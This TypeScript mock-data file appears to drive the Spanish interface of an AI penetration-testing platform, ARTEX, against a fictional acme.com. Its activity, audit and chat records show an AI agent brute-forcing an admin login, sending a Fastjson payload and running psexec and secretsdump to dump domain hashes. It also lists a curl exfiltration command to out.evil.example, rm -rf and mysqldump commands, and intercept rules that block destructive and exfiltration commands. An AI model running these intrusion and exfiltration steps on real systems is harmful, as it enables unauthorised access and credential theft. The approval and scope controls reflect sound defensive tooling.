    worker: "mainagent",
    ts: T("2026-07-26T00:22:12Z"),
    kind: "text",
    summary:
      "Confirmado el compromiso: ruta de ataque: RCE de Fastjson en shop → escalada de privilegios en la DMZ → exportar credenciales del dominio con el Jenkins interno → svc_deploy pertenece a los administradores de dominio → psexec a DC01 como SYSTEM → secretsdump del hash de todo el dominio: los cuatro objetivos logrados/en marcha.",
  },
];

export function activityForTask(): Activity[] {
  return activity;
}

// ── Estadísticas de tokens ───────────────────────────────────────────────────
export const tokenWorkers: TokenUsage[] = [
  {
    worker: "planner",
    input_tokens: 320000,
    output_tokens: 24000,
    cache_read_tokens: 210000,
    cache_write_tokens: 33000,
  },
  {
    worker: "work#1",
    input_tokens: 288000,
    output_tokens: 21000,
    cache_read_tokens: 190000,
    cache_write_tokens: 28000,
  },
  {
    worker: "work#2",
    input_tokens: 402000,
    output_tokens: 31000,
    cache_read_tokens: 280000,
    cache_write_tokens: 41000,
  },
  {
    worker: "work#3",
    input_tokens: 274500,
    output_tokens: 20320,
    cache_read_tokens: 210400,
    cache_write_tokens: 30000,
  },
  { worker: "workG", input_tokens: 88000, output_tokens: 5200, cache_read_tokens: 60000, cache_write_tokens: 8000 },
  { worker: "work#6", input_tokens: 64000, output_tokens: 4100, cache_read_tokens: 42000, cache_write_tokens: 6000 },
  { worker: "work#7", input_tokens: 132000, output_tokens: 8600, cache_read_tokens: 90000, cache_write_tokens: 12000 },
  { worker: "work#8", input_tokens: 74000, output_tokens: 4700, cache_read_tokens: 50000, cache_write_tokens: 7000 },
  { worker: "work#9", input_tokens: 82000, output_tokens: 5100, cache_read_tokens: 56000, cache_write_tokens: 8000 },
  { worker: "work#10", input_tokens: 46000, output_tokens: 3200, cache_read_tokens: 30000, cache_write_tokens: 4500 },
  { worker: "work#11", input_tokens: 96000, output_tokens: 6200, cache_read_tokens: 64000, cache_write_tokens: 9500 },
  { worker: "work#12", input_tokens: 108000, output_tokens: 6800, cache_read_tokens: 72000, cache_write_tokens: 10000 },
  { worker: "work#13", input_tokens: 144000, output_tokens: 9200, cache_read_tokens: 96000, cache_write_tokens: 14000 },
];

// Replica TokenStatsBySession: el uso completado se indexa por la sesión estable de la interfaz
// (main | plan | intent:<id>) y no por el nombre reutilizable del ejecutor work#N.
export const tokenSessions: SessionTokenUsage[] = (() => {
  const totals = new Map<string, SessionTokenUsage>();
  for (const item of activity) {
    if (item.kind !== "result") continue;
    let session = "";
    if (item.worker === "mainagent") session = "main";
    else if (item.worker === "planner") session = "plan";
    else if (item.intent_id) session = `intent:${item.intent_id}`;
    if (!session) continue;
    const current = totals.get(session) ?? {
      session,
      input_tokens: 0,
      output_tokens: 0,
      cache_read_tokens: 0,
      cache_write_tokens: 0,
    };
    current.input_tokens += item.input_tokens ?? 0;
    current.output_tokens += item.output_tokens ?? 0;
    current.cache_read_tokens += item.cache_read_tokens ?? 0;
    current.cache_write_tokens += item.cache_write_tokens ?? 0;
    totals.set(session, current);
  }
  return [...totals.values()];
})();

export const tokenTotal: TokenTotal = grandTotal;

export const dailyTokens: DailyTokenBucket[] = Array.from({ length: 30 }, (_, i) => {
  const d = new Date("2026-07-26T00:00:00Z");
  d.setUTCDate(d.getUTCDate() - (29 - i));
  const wave = 40000 + Math.round(30000 * Math.abs(Math.sin(i / 3)));
  return {
    date: d.toISOString().slice(0, 10),
    input_tokens: wave,
    output_tokens: Math.round(wave * 0.08),
    cache_read_tokens: Math.round(wave * 0.7),
    cache_write_tokens: Math.round(wave * 0.12),
  };
});

export const convTokens: ConvTokenSummary[] = [
  {
    llm_profile_id: 1,
    created_at: T("2026-07-25T10:00:00Z"),
    input_tokens: 42000,
    output_tokens: 3800,
    cache_read_tokens: 26000,
    cache_write_tokens: 5200,
  },
  {
    llm_profile_id: 2,
    created_at: T("2026-07-24T16:00:00Z"),
    input_tokens: 18000,
    output_tokens: 1600,
    cache_read_tokens: 9000,
    cache_write_tokens: 2100,
  },
];

// ── Tráfico ──────────────────────────────────────────────────────────────────
const exchanges = [
  ["x-1", "www.acme.com", "GET", "https://www.acme.com/", 200, "text/html", 48213],
  ["x-2", "www.acme.com", "GET", "https://www.acme.com/search?q=test", 200, "text/html", 5120],
  ["x-3", "www.acme.com", "GET", "https://www.acme.com/.git/HEAD", 200, "text/plain", 23],
  ["x-4", "admin.acme.com", "GET", "https://admin.acme.com/login", 200, "text/html", 12044],
  ["x-5", "admin.acme.com", "POST", "https://admin.acme.com/login", 302, "text/html", 0],
  ["x-6", "admin.acme.com", "GET", "https://admin.acme.com/dashboard", 200, "text/html", 33120],
  ["x-7", "admin.acme.com", "GET", "https://admin.acme.com/api/users?page=1", 200, "application/json", 8842],
  ["x-8", "api.acme.com", "GET", "https://api.acme.com/v1/orders?id=1001", 200, "application/json", 640],
  ["x-9", "api.acme.com", "GET", "https://api.acme.com/v1/orders?id=1002", 200, "application/json", 655],
  ["x-10", "api.acme.com", "GET", "https://api.acme.com/v1/users/me", 200, "application/json", 312],
  ["x-11", "api.acme.com", "GET", "https://api.acme.com/v1/admin", 401, "application/json", 45],
  ["x-12", "shop.acme.com", "GET", "https://shop.acme.com/checkout", 200, "text/html", 21990],
  ["x-13", "shop.acme.com", "POST", "https://shop.acme.com/pay", 200, "application/json", 128],
  ["x-14", "www.acme.com", "GET", "https://www.acme.com/robots.txt", 200, "text/plain", 88],
  ["x-15", "shop.acme.com", "POST", "https://shop.acme.com/api/import", 500, "application/json", 2048],
  ["x-16", "shop.acme.com", "POST", "https://shop.acme.com/api/import", 200, "application/json", 0],
  ["x-17", "10.10.10.20", "GET", "http://10.10.10.20:8080/script", 200, "text/html", 14200],
  ["x-18", "10.10.10.20", "POST", "http://10.10.10.20:8080/scriptText", 200, "text/plain", 86],
  ["x-19", "10.10.10.10", "POST", "https://10.10.10.10:445/psexec", 200, "application/octet-stream", 0],
] as const;

export const traffic: TrafficResp = {
  enabled: true,
  proxy: ":8788",
  count: exchanges.length,
  total: exchanges.length,
  page: 0,
  size: 100,
  exchanges: exchanges.map(([id, host, method, url, status, ct, len], i) => ({
    id,
    host,
    method,
    url,
    status,
    content_type: ct,
    resp_len: len,
    ts: T(`2026-07-26T0${1 + (i % 3)}:${String(10 + i).padStart(2, "0")}:00Z`),
  })),
};

// Hosts distintos con sus conteos, derivados de los intercambios de arriba (selector de objetivo).
const hostCounts: Record<string, number> = {};
for (const [, host] of exchanges) hostCounts[host] = (hostCounts[host] ?? 0) + 1;
export const trafficHosts: TrafficHost[] = Object.entries(hostCounts).map(([host, count]) => ({ host, count }));

export const trafficDetail: TrafficDetail = {
  req: `GET /v1/orders?id=1002 HTTP/1.1
Host: api.acme.com
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9...
User-Agent: ARTEX-worker/1.0
Accept: application/json

`,
  resp: `HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 655

{
  "order_id": 1002,
  "user_id": 77,
  "amount": 1299.00,
  "address": "Distrito de Chaoyang, Beijing ****",
  "phone": "138****6021",
  "items": [{ "sku": "A-100", "qty": 1 }]
}`,
};

// ── Seguridad / Auditoría ────────────────────────────────────────────────────
export const audit: Audit = {
  attributions: { allow: 312, block: 9 },
  entries: [
    {
      ts: T("2026-07-26T03:33:00Z"),
      tool: "bash",
      action: "allow",
      command: "curl -s -d 'username=admin...' https://admin.acme.com/login",
    },
    {
      ts: T("2026-07-26T03:57:00Z"),
      tool: "bash",
      action: "allow",
      command: "curl -s -b 'session=...' https://admin.acme.com/api/users",
    },
    {
      ts: T("2026-07-26T02:10:00Z"),
      tool: "bash",
      action: "block",
      reason: "Objetivo fuera de alcance: out.evil.example",
      command: "curl https://out.evil.example/exfil",
    },
    {
      ts: T("2026-07-25T22:03:00Z"),
      tool: "bash",
      action: "allow",
      command: "sqlmap -u 'https://www.acme.com/search?q=1' --batch",
    },
    {
      ts: T("2026-07-25T21:00:00Z"),
      tool: "bash",
      action: "block",
      reason: "Comando destructivo bloqueado: rm -rf denegado",
      command: "rm -rf /var/www",
    },
    {
      ts: T("2026-07-25T20:30:00Z"),
      tool: "bash",
      action: "allow",
      command: "git-dumper https://www.acme.com/.git/ /tmp/acme",
    },
    {
      ts: T("2026-07-25T15:20:00Z"),
      tool: "bash",
      action: "allow",
      command:
        "curl -s -H 'Content-Type: application/json' -d '{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\"...}' https://shop.acme.com/api/import",
    },
    {
      ts: T("2026-07-25T21:40:00Z"),
      tool: "bash",
      action: "allow",
      command: "curl -s -d 'script=println+\"whoami\"...' http://10.10.10.20:8080/scriptText",
    },
    {
      ts: T("2026-07-26T00:00:00Z"),
      tool: "bash",
      action: "allow",
      command: "impacket-psexec acme.local/svc_deploy@10.10.10.10",
    },
    {
      ts: T("2026-07-26T00:05:00Z"),
      tool: "bash",
      action: "block",
      reason: "Exfiltración de datos bloqueada: secretsdump requiere aprobación",
      command: "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc",
    },
    {
      ts: T("2026-07-26T00:06:00Z"),
      tool: "bash",
      action: "allow",
      command: "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc  # Aprobado: permitido",
    },
  ],
};

// ── Perfiles de LLM ──────────────────────────────────────────────────────────
export const llmProfiles: LLMProfile[] = [
  {
    id: "1",
    name: "Claude Opus 4.8",
    format: "anthropic",
    model: "claude-opus-4-8",
    api_key_hint: "…a3f2",
    rate_per_second: 0,
    rate_per_minute: 0,
    context_window_k: 1000,
    thinking_type: "enabled",
    reasoning_effort: "high",
    is_default: true,
    priority: 0,
    pool_exclude: false,
    // En anthropic el nombre del campo es fijo, por eso max_tokens_field siempre está vacío.
    max_tokens: 0,
    max_tokens_field: "",
  },
  {
    id: "2",
    name: "DeepSeek V4",
    format: "openai",
    base_url: "https://api.deepseek.com",
    model: "deepseek-v4-flash",
    api_key_hint: "…9c11",
    rate_per_second: 0,
    rate_per_minute: 60,
    context_window_k: 128,
    thinking_type: "",
    reasoning_effort: "",
    is_default: false,
    priority: 10,
    pool_exclude: false,
    // Formato openai + modelo de razonamiento: el tope va en max_completion_tokens.
    max_tokens: 8192,
    max_tokens_field: "max_completion_tokens",
  },
];

export const llmConfig = {
  configured: true,
  provider: "anthropic",
  model: "claude-opus-4-8",
  base_url: "",
  proxy: "",
  key_set: true,
  rate_per_second: 0,
  rate_per_minute: 0,
  context_window_k: 1000,
  thinking_type: "enabled",
  reasoning_effort: "high",
};

// ── Agentes ──────────────────────────────────────────────────────────────────
export const agents: Agent[] = [
  {
    id: "1001",
    key: "retester",
    name: "Reprueba de vulnerabilidad",
    role: "assistant",
    builtin: false,
    enabled: true,
    description: "Lanzar manualmente desde el detalle de la vulnerabilidad: guardar la conclusión de la reprueba",
    max_turns: 0,
    mcp_count: 0,
    skill_count: 0,
    tool_count: 2,
  },
  {
    id: "1",
    key: "goals",
    name: "Descomponedor de objetivos",
    role: "goals",
    builtin: true,
    enabled: true,
    description: "Dividir la tarea en subobjetivos explorables",
    max_turns: 8,
    mcp_count: 0,
    skill_count: 1,
    tool_count: 3,
  },
  {
    id: "2",
    key: "planner",
    name: "Planner",
    role: "planner",
    builtin: true,
    enabled: true,
    description: "Leer la ruta, evaluar el objetivo, generar la intención",
    max_turns: 0,
    mcp_count: 1,
    skill_count: 2,
    tool_count: 9,
  },
  {
    id: "3",
    key: "mainagent",
    name: "Agente principal",
    role: "mainagent",
    builtin: true,
    enabled: true,
    description: "Con intervención humana: inyectar una pista / intención de alta prioridad",
    max_turns: 0,
    web_search: true,
    mcp_count: 2,
    skill_count: 3,
    tool_count: 11,
  },
  {
    id: "4",
    key: "worker",
    name: "Agente de trabajo",
    role: "worker",
    builtin: true,
    enabled: true,
    description: "reclamar la intención → ejecutar herramientas de Kali → escribir de vuelta en el grafo",
    max_turns: 40,
    run_seconds: 1800,
    web_search: false,
    interactive_shell: true,
    mcp_count: 2,
    skill_count: 3,
    tool_count: 14,
  },
  {
    id: "5",
    key: "recon-bot",
    name: "Robot de reconocimiento (personalizado)",
    role: "custom",
    builtin: false,
    enabled: true,
    description: "Reconocimiento pasivo programado sobre los activos nuevos",
    max_turns: 12,
    mcp_count: 1,
    skill_count: 1,
    tool_count: 4,
  },
];

const promptVars: PromptVar[] = [
  {
    name: "Goal",
    description: "Objetivos de la tarea actual",
    example: "Se obtuvo acceso de administrador al backend de acme.com",
    source: "runtime",
  },
  {
    name: "AssetSummary",
    description: "Resumen del grafo de activos",
    example: "6 Subdomains / 3 IPs / 4 apps / 4 endpoints",
    source: "distilled",
  },
  {
    name: "RouteHint",
    description: "Pista de la ruta de exploración",
    example: "Priorizar las superficies con privilegios excesivos del backend y la API",
    source: "exploration",
  },
];

const promptVersions: PromptVersion[] = [
  {
    version: 3,
    ts: T("2026-07-25T10:00:00Z"),
    note: "Mejorar la guía de detección de privilegios excesivos",
    template_text: "Eres el planificador de ARTEX……",
  },
  {
    version: 2,
    ts: T("2026-07-20T10:00:00Z"),
    note: "Ajuste fino inicial",
    template_text: "Eres el planificador de ARTEX (v2)……",
  },
];

export function agentDetail(key: string): AgentDetail {
  const a = agents.find((x) => x.key === key) ?? agents[1];
  return {
    agent: a,
    prompt: `Eres «${a.name}» de ARTEX.\nObjetivo: {{.Goal}}\nResumen de activos: {{.AssetSummary}}\nPista de ruta: {{.RouteHint}}\nAvanza la exploración con la información anterior; escribe los resultados de vuelta en el grafo mediante herramientas.`,
    variables: promptVars,
    versions: promptVersions,
    visibility: { mcp: [1, 2], skill: ["api-recon", "playwright-cli"] },
    wrapup_prompt: "",
    wrapup_default: "Poco tiempo/pasos: resume los hallazgos y marca el estado final de la intención.",
    wrapup_max_turns: 0,
    wrapup_max_turns_default: 3,
    task_timeout_wrapup_supported: a.key === "worker" || a.key === "planner",
    task_timeout_wrapup_default: "La tarea agotó el tiempo: cierra y guarda las conclusiones.",
    task_timeout_wrapup_max_turns_default: 2,
  };
}

// ── MCP ──────────────────────────────────────────────────────────────────────
export const mcpServers: MCPServer[] = [
  {
    id: 1,
    name: "shodan",
    transport: "http",
    url: "https://mcp.shodan.io/sse",
    args: [],
    env: {},
    enabled: true,
    tools: ["host_info", "search", "dns_resolve"],
  },
  {
    id: 2,
    name: "playwright",
    transport: "stdio",
    command: "npx",
    args: ["-y", "@playwright/mcp"],
    env: {},
    enabled: true,
    tools: ["browser_navigate", "browser_click", "browser_snapshot"],
  },
];

export const mcpToolsById: Record<number, MCPTool[]> = {
  1: [
    { name: "host_info", description: "Consultar la información del host en Shodan por IP" },
    { name: "search", description: "Búsqueda en Shodan" },
    { name: "dns_resolve", description: "Resolución DNS" },
  ],
  2: [
    { name: "browser_navigate", description: "Abrir una URL en el navegador" },
    { name: "browser_click", description: "Hacer clic en un elemento" },
    { name: "browser_snapshot", description: "Capturar un snapshot de accesibilidad" },
  ],
};

// ── Skills ───────────────────────────────────────────────────────────────────
export const skills: SkillItem[] = [
  {
    name: "api-recon",
    description:
      "Reconocer y enumerar las superficies con privilegios excesivos de las API REST/GraphQL; usar en endpoints nuevos.",
    license: "MIT",
    mcps: [],
    files: ["SKILL.md", "scripts/enum.py"],
    calls: 24,
    tasks: 6,
    usage_agents: ["worker", "planner"],
    last_used: "2026-08-20T09:12:00Z",
  },
  {
    name: "playwright-cli",
    description: "Rastreo dinámico y captura con Playwright; para sitios renderizados con JS.",
    mcps: ["playwright"],
    files: ["SKILL.md"],
    calls: 7,
    tasks: 3,
    usage_agents: ["worker"],
    last_used: "2026-08-19T21:40:00Z",
  },
  {
    name: "scopesentry",
    description: "Importar activos de ScopeSentry al alcance de la empresa: para importaciones en lote.",
    files: ["SKILL.md", "assets/mapping.md"],
    calls: 0,
    tasks: 0,
    usage_agents: [],
  },
];

export const skillCalls: SkillCall[] = [
  { ts: "2026-08-20T09:12:00Z", agent_key: "worker", task_id: 42, session_id: "", args_len: 128 },
  { ts: "2026-08-20T08:03:00Z", agent_key: "planner", task_id: 42, session_id: "", args_len: 0 },
  { ts: "2026-08-19T17:55:00Z", agent_key: "worker", task_id: 37, session_id: "", args_len: 64 },
];

export const missingSkills: MissingSkill[] = [
  { skill: "jwt-forge", calls: 3, agents: ["worker"], last_used: "2026-08-20T07:20:00Z" },
];

// ── Herramientas ─────────────────────────────────────────────────────────────
export const tools: Tool[] = [
  {
    key: "bash",
    system: true,
    description: "Ejecutar un comando de shell en Kali (sujeto a control de alcance/destructivo)",
    schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] },
    agents: ["worker", "mainagent"],
    enabled: true,
    kind: "builtin",
    calls: 1842,
  },
  {
    key: "report_finding",
    system: true,
    description: "Reportar un hallazgo de seguridad y enlazarlo a los nodos relacionados",
    schema: {
      type: "object",
      properties: {
        vulnclass: { type: "string" },
        severity: { type: "string" },
        summary: { type: "string" },
        evidence: { type: "string" },
      },
      required: ["vulnclass", "severity", "summary"],
    },
    agents: ["worker"],
    enabled: true,
    kind: "builtin",
    calls: 96,
  },
  {
    key: "upsert_asset",
    system: true,
    description: "Escribir/actualizar un nodo de activo",
    schema: { type: "object", properties: { type: { type: "string" }, value: { type: "string" } } },
    agents: ["worker"],
    enabled: true,
    kind: "builtin",
    calls: 417,
  },
  {
    key: "list_goals",
    system: true,
    description: "Listar los objetivos y el estado de la tarea actual",
    schema: { type: "object", properties: {} },
    agents: ["planner"],
    enabled: true,
    kind: "builtin",
    calls: 238,
  },
  {
    key: "nuclei_scan",
    system: false,
    description: "Personalizado: ejecutar una plantilla dada con nuclei",
    schema: {
      type: "object",
      properties: { target: { type: "string" }, template: { type: "string" } },
      required: ["target"],
    },
    agents: ["worker"],
    enabled: true,
    kind: "command",
    exec: { command: "nuclei", args: ["-u", "{{target}}"] },
    calls: 31,
  },
];

// ── Ajustes ──────────────────────────────────────────────────────────────────
export const settings: Settings = {
  traffic_capture: true,
  agent_traffic_binding: false,
  llm_record: false,
  web_search_enabled: true,
  web_search_backend: "ddgs",
  brave_key_set: false,
  tavily_key_set: true,
  web_search_proxy: "",
  global_proxy: "",
  python_interpreter: "/usr/bin/python3",
  workers: 3,
  llm_pool_enabled: true,
  llm_pool_bind_fallback: false,
  noa_compaction: false,
};

// ── Rotación de LLM (conmutación por error) ─────────────────────────────────
// demo: la configuración activa está bien; a la de respaldo se le acaba de abrir el cortacircuitos
// por saldo insuficiente y está en enfriamiento.
export const llmPool: LLMPoolStatus = {
  enabled: true,
  bind_fallback: false,
  chain: [
    {
      profile_id: "1",
      name: "Claude Opus 4.8",
      model: "claude-opus-4-8",
      format: "anthropic",
      priority: 0,
      active: true,
      excluded: false,
      state: "ok",
      fails: 0,
      trips: 0,
      cooldown_secs: 0,
    },
    {
      profile_id: "2",
      name: "DeepSeek V4",
      model: "deepseek-v4-flash",
      format: "openai",
      priority: 10,
      active: false,
      excluded: false,
      state: "tripped",
      fails: 0,
      trips: 1,
      cooldown_secs: 42,
      last_error: "openai: estado 402: saldo insuficiente",
      last_at: T("2026-07-26T00:10:00Z"),
    },
  ],
};

// ── Intercepción ─────────────────────────────────────────────────────────────
export const interceptRules: InterceptRule[] = [
  {
    id: 1,
    name: "Los comandos destructivos requieren aprobación",
    enabled: true,
    priority: 10,
    match_target: "tool_input",
    match_type: "regex",
    pattern: "rm\\s+-rf|mkfs|dd\\s+if=",
    action: "ask",
    message: "Comando destructivo detectado: se necesita aprobación manual",
    timeout_enabled: true,
    timeout_seconds: 120,
    timeout_action: "deny",
    created_at: T("2026-07-20T10:00:00Z"),
    updated_at: T("2026-07-20T10:00:00Z"),
  },
  {
    id: 2,
    name: "Tráfico saliente denegado",
    enabled: true,
    priority: 20,
    match_target: "tool_input",
    match_type: "string",
    pattern: "exfil",
    action: "deny",
    message: "Presunta salida de datos",
    timeout_enabled: false,
    timeout_seconds: 0,
    timeout_action: "deny",
    created_at: T("2026-07-21T10:00:00Z"),
    updated_at: T("2026-07-21T10:00:00Z"),
  },
];

export const interceptPending: InterceptPending[] = [
  {
    id: 101,
    rule_id: 1,
    task_id: "t-acme-web",
    agent_name: "work#3",
    tool_name: "bash",
    tool_input: { command: "mysqldump -h 203.0.113.10 -uroot acme_prod > /tmp/dump.sql" },
    status: "pending",
    reason: "La exportación completa de la base de datos requiere aprobación manual",
    created_at: T("2026-07-26T03:58:00Z"),
  },
];

export const interceptHistory: InterceptApprovalRow[] = [
  {
    id: 90,
    rule_id: 1,
    task_id: "t-acme-web",
    agent_name: "work#1",
    tool_name: "bash",
    tool_input: { command: "dd if=/dev/zero of=/tmp/x" },
    status: "denied",
    reason: "Los comandos destructivos requieren aprobación",
    created_at: T("2026-07-25T20:00:00Z"),
    decided_at: T("2026-07-25T20:01:00Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "Los comandos destructivos requieren aprobación",
  },
  {
    id: 91,
    task_id: "t-acme-api",
    agent_name: "work#2",
    tool_name: "bash",
    tool_input: { command: "rm -rf /var/www/html" },
    status: "denied",
    reason: "[Modelo] Borrar el archivo de producción objetivo (D4)",
    created_at: T("2026-07-25T18:00:00Z"),
    decided_at: T("2026-07-25T18:00:05Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "",
  },
  {
    id: 92,
    rule_id: 2,
    task_id: "t-acme-web",
    agent_name: "work#13",
    tool_name: "bash",
    tool_input: { command: "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc" },
    status: "allowed",
    reason: "Tráfico saliente denegado",
    created_at: T("2026-07-26T00:05:00Z"),
    decided_at: T("2026-07-26T00:06:00Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "Tráfico saliente denegado",
  },
  {
    id: 93,
    task_id: "t-acme-web",
    agent_name: "work#7",
    tool_name: "bash",
    tool_input: { command: 'mysql -e "DROP TABLE users_bak_0921"' },
    status: "pending",
    reason: "[Modelo] Presunta tabla de respaldo, no se puede determinar si son datos de producción",
    created_at: T("2026-07-25T15:14:00Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "",
  },
];

// Los datos de prueba del detalle de aprobación usan ejemplos inofensivos de redacción de informes.
interceptHistory.unshift({
  id: 94,
  task_id: "t-acme-web",
  agent_name: "work#1",
  tool_name: "Write",
  tool_input: {
    path: "reports/summary.md",
    content: "# Resumen de la revisión\n\nLa verificación actual terminó; compilar la evidencia y las recomendaciones.",
  },
  status: "allowed",
  decision_source: "model",
  reason: "[Modelo] Escribir las conclusiones de la revisión en un informe local, sin modificar datos del negocio.",
  created_at: T("2026-07-26T08:00:00Z"),
  decided_at: T("2026-07-26T08:00:02Z"),
  conv_title: "",
  conv_agent_key: "",
  rule_name: "",
});

export const interceptDetails: Record<number, InterceptAudit> = {
  94: {
    run_id: "demo-run-report",
    tool_use_id: "call-write-report",
    correlation: "exact",
    input_digest: "a3b458eca3b458eca3b458eca3b458eca3b458eca3b458eca3b458eca3b458ec1234",
    user_message:
      "Organizar las revisiones completadas; escribir conclusiones y un índice de evidencia en reports/summary.md.\nConservar lo que quede por verificar; no modificar datos del negocio.",
    context: [
      { kind: "user", text: "Agregar la evidencia actual y generar el resumen de la revisión." },
      {
        kind: "tool_use",
        tool: "Read",
        tool_use_id: "call-read-evidence",
        text: '{"path":"reports/evidence-index.json"}',
      },
      {
        kind: "tool_result",
        tool: "Read",
        tool_use_id: "call-read-evidence",
        text: "Se leyeron 3 entradas de evidencia.\nEl registro incluye la hora de la solicitud, un resumen del resultado y la ruta del archivo local.",
      },
    ],
    captured_at: T("2026-07-26T08:00:00Z"),
    initial_action: "allow",
    initial_reason:
      "[Modelo] Escribir las conclusiones de la revisión en un informe local, sin modificar datos del negocio.",
    effective_action: "allow",
    config_digest: "b4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fd1234",
    profile_id: 1,
    execution_status: "succeeded",
    output: "Se escribió reports/summary.md con éxito\nSe escribieron 68 caracteres en total.",
    execution_ended_at: T("2026-07-26T08:00:03Z"),
  },
  93: {
    run_id: "demo-run-review",
    tool_use_id: "call-pending-review",
    correlation: "exact",
    input_digest: "c5d670aec5d670aec5d670aec5d670aec5d670aec5d670aec5d670aec5d670ae1234",
    user_message: "Revisar el propósito de la tabla de respaldo; confirmar antes de borrar.",
    context: [],
    captured_at: T("2026-07-25T15:14:00Z"),
    initial_action: "ask",
    initial_reason: "[Modelo] Presunta tabla de respaldo, no se puede confirmar si son datos de producción.",
    profile_id: 1,
    execution_status: "not_started",
  },
};

// ── Conversaciones (chat) ────────────────────────────────────────────────────
export const conversations: Conversation[] = [
  {
    id: 1,
    agent_key: "mainagent",
    title: "acme: discusión del punto de entrada del backend",
    llm_profile_id: 1,
    pinned: true,
    pinned_at: T("2026-07-26T04:00:00Z"),
    created_at: T("2026-07-25T10:00:00Z"),
    updated_at: T("2026-07-26T03:40:00Z"),
  },
  {
    id: 2,
    agent_key: "mainagent",
    title: "API: análisis de la superficie de escalada de privilegios",
    llm_profile_id: 2,
    created_at: T("2026-07-24T16:00:00Z"),
    updated_at: T("2026-07-24T17:20:00Z"),
  },
  {
    id: 3,
    agent_key: "mainagent",
    title: "Movimiento lateral en la red interna · planificación de la ruta de ataque DMZ→controlador de dominio",
    llm_profile_id: 1,
    created_at: T("2026-07-25T15:45:00Z"),
    updated_at: T("2026-07-26T00:25:00Z"),
  },
];

export const conversationMessages: Record<number, Activity[]> = {
  1: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-07-25T10:00:00Z"),
      kind: "user",
      summary: "¿Identificar la ubicación del backend y el punto de entrada inicial?",
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:04Z"),
      kind: "thinking",
      summary:
        "Confirmar la pila tecnológica y las defensas (captcha/límite de intentos) del inicio de sesión de admin.acme.com antes de elegir credenciales por defecto o diccionario.",
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:06Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c11",
      summary: "curl -s https://admin.acme.com/login | grep -Eo 'element-ui|captcha|csrf'",
    },
    {
      seq: 4,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:08Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c11",
      summary: "element-ui\ncsrf",
      detail: "El backend Element-UI tiene token CSRF pero no captcha.",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:20Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c12",
      summary:
        "for i in 1 2 3 4 5; do curl -s -o /dev/null -w '%{http_code}\\n' -d 'username=x&password=y' https://admin.acme.com/login; done",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:24Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c12",
      summary: "401\\n401\\n401\\n401\\n401",
      detail: "5 intentos seguidos sin bloqueo ni captcha → sin límite de intentos; se puede hacer fuerza bruta.",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:30Z"),
      kind: "text",
      summary:
        "Conclusión: backend Element-UI, sin captcha, sin límite de intentos. Orden de entrada: ① probar primero la lista de credenciales por defecto (admin/admin, admin/admin123, admin/123456); ② si no funciona, probar el diccionario top-1000; se agregó «prueba de credenciales por defecto del backend» como intención de alta prioridad al agente de trabajo.",
    },
    { seq: 8, worker: "user", ts: T("2026-07-26T03:40:00Z"), kind: "user", summary: "¿Funcionó?" },
    {
      seq: 9,
      worker: "mainagent",
      ts: T("2026-07-26T03:40:05Z"),
      kind: "text",
      summary:
        "Funcionó: admin/admin123 inició sesión; registrado como hallazgo de severidad alta que confirma el acceso de administrador al backend. Sigue: datos de usuarios (objetivo ②).",
    },
  ],
  2: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-07-24T16:00:00Z"),
      kind: "user",
      summary: "Esbozar las superficies de escalada de privilegios de api.acme.com.",
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:05Z"),
      kind: "thinking",
      summary:
        "Sondear los métodos de autenticación y los endpoints clave de la API y luego evaluar los riesgos de IDOR/JWT.",
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:10Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c21",
      summary: "curl -s https://api.acme.com/v1/users/me -H 'Authorization: Bearer <self>' | jq '{id,role}'",
    },
    {
      seq: 4,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:12Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c21",
      summary: '{ "id": 42, "role": "user" }',
      detail: "Token de usuario estándar utilizable.",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:30Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c22",
      summary: "echo '<jwt>' | cut -d. -f1 | base64 -d; # Revisar el algoritmo",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:31Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c22",
      summary: '{"alg":"HS256","typ":"JWT"}',
      detail: "HS256: firma simétrica; una clave débil se puede falsificar por fuerza bruta offline.",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-24T16:01:00Z"),
      kind: "text",
      summary:
        "Dos vectores de escalada de privilegios: ① /v1/orders?id= usa IDs autoincrementales → IDOR típica: cambiar el ID para leer pedidos de otros; ② JWT con HS256: intentar descifrar la clave con john/hashcat → se puede falsificar cualquier 'sub' y escalar privilegios; se crearon intenciones separadas. Recomiendo empezar por la IDOR (bajo costo, impacto directo).",
    },
  ],
  3: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-07-25T15:45:00Z"),
      kind: "user",
      summary: "Shell lista, ¿qué sigue para el ataque a la red interna?",
    },
    {
      seq: 2,
